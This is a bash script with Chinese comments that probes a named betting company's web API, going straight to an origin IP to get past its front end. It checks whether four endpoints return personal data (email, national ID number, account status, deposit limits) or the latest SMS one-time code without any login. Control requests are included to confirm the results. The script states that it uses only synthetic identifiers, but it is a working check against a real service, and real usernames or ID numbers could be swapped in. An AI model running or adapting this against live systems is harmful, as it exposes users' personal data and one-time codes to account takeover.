#!/usr/bin/env bash
# MozzartWS 未认证 PII/OTP 查询面 —— 匿名可调用性验证（零凭据，只用合成标识）
# 用法: bash mozzartws_unauth_pii_check.sh <API_HOST> <ORIGIN_IP>
# 例:   bash mozzartws_unauth_pii_check.sh api.mozzartbet.com 37.77.169.11
set -u
HOST=${1:?usage: $0 <API_HOST> <ORIGIN_IP>}
IP=${2:?usage: $0 <API_HOST> <ORIGIN_IP>}
CTX=${CTX:-/MozzartWS}
CTX_ALT=${CTX_ALT:-/MozzartWS}   # 若不命中，改 /MozzartWS-<租户简码>
C=(curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0')
U="probe$(date +%s)$RANDOM"
ID=9999999999999          # 13 位合成证件号

hit=0; miss=0
chk(){ # chk <label> <url> [extra curl args...]
  local label=$1 url=$2; shift 2
  local out body code
  out=$("${C[@]}" "$@" -o /tmp/.b.$$ -w '%{http_code} %{size_download} %{content_type}' "$url")
  body=$(cat /tmp/.b.$$ 2>/dev/null); rm -f /tmp/.b.$$
  code=${out%% *}
  if [ "$code" = "200" ] && printf '%s' "$body" | grep -qE '"(email|identityNumber|userBlocked|lcMemberId|lcmemberid|status|depositLimit)"'; then
    hit=$((hit+1)); echo "[+] $label  $out"; echo "    $body"
  elif [ "$code" = "200" ] && [ "$body" = "" ]; then
    hit=$((hit+1)); echo "[+] $label  $out  (200 空体 = handler 执行且未鉴权)"
  else
    miss=$((miss+1)); echo "[-] $label  $out"; printf '    %.160s\n' "$body"
  fi
}

echo "[*] host=$HOST ip=$IP ctx=$CTX probe_user=$U id=$ID"

chk "get-webuser-data-for-payspot (username→email/身份证/封禁态)" \
    "https://$HOST$CTX/external.json/get-webuser-data-for-payspot?username=$U"
chk "get-user-identity (身份证→用户/状态/限额)" \
    "https://$HOST$CTX/dashboard/get-user-identity?identity_number=$ID"
chk "validate-user-for-sms-payment (身份证→用户/状态)" \
    "https://$HOST$CTX/dashboard/validate-user-for-sms-payment?identity_number=$ID"
chk "last-otp-code (最近短信 OTP handler)" \
    "https://$HOST$CTX/external.json/last-otp-code?username=$U"

echo "--- 对照组（必须成立，否则上面的 200 可能是兜底页） ---"
chk_dummy(){ local out; out=$("${C[@]}" "$@" -o /tmp/.b.$$ -w '%{http_code} %{size_download}' "$2"); local body; body=$(cat /tmp/.b.$$); rm -f /tmp/.b.$$; echo "    $1 -> $out  $(printf '%.80s' "$body")"; }
chk_dummy "POST webuser-balance 应 401 access control validation" \
    "https://$HOST$CTX/external.json/webuser-balance" -X POST -H 'Content-Type: application/json' -d '{}'
chk_dummy "GET 随机路径 应 404" \
    "https://$HOST$CTX/zz-no-such-path-$RANDOM"
chk_dummy "OPTIONS get-webuser-data-for-payspot 应 200 WADL" \
    "https://$HOST$CTX/external.json/get-webuser-data-for-payspot" -X OPTIONS

echo "[=] 命中 $hit 条 / 未命中 $miss 条"
echo "[=] 判据: 200 + 业务字段 schema（命中真实标识即回填真实值），且 POST 401 / 随机路径 404 三件套齐全"
echo "[!] 只用合成标识；不批量枚举、不读取真实 PII/OTP"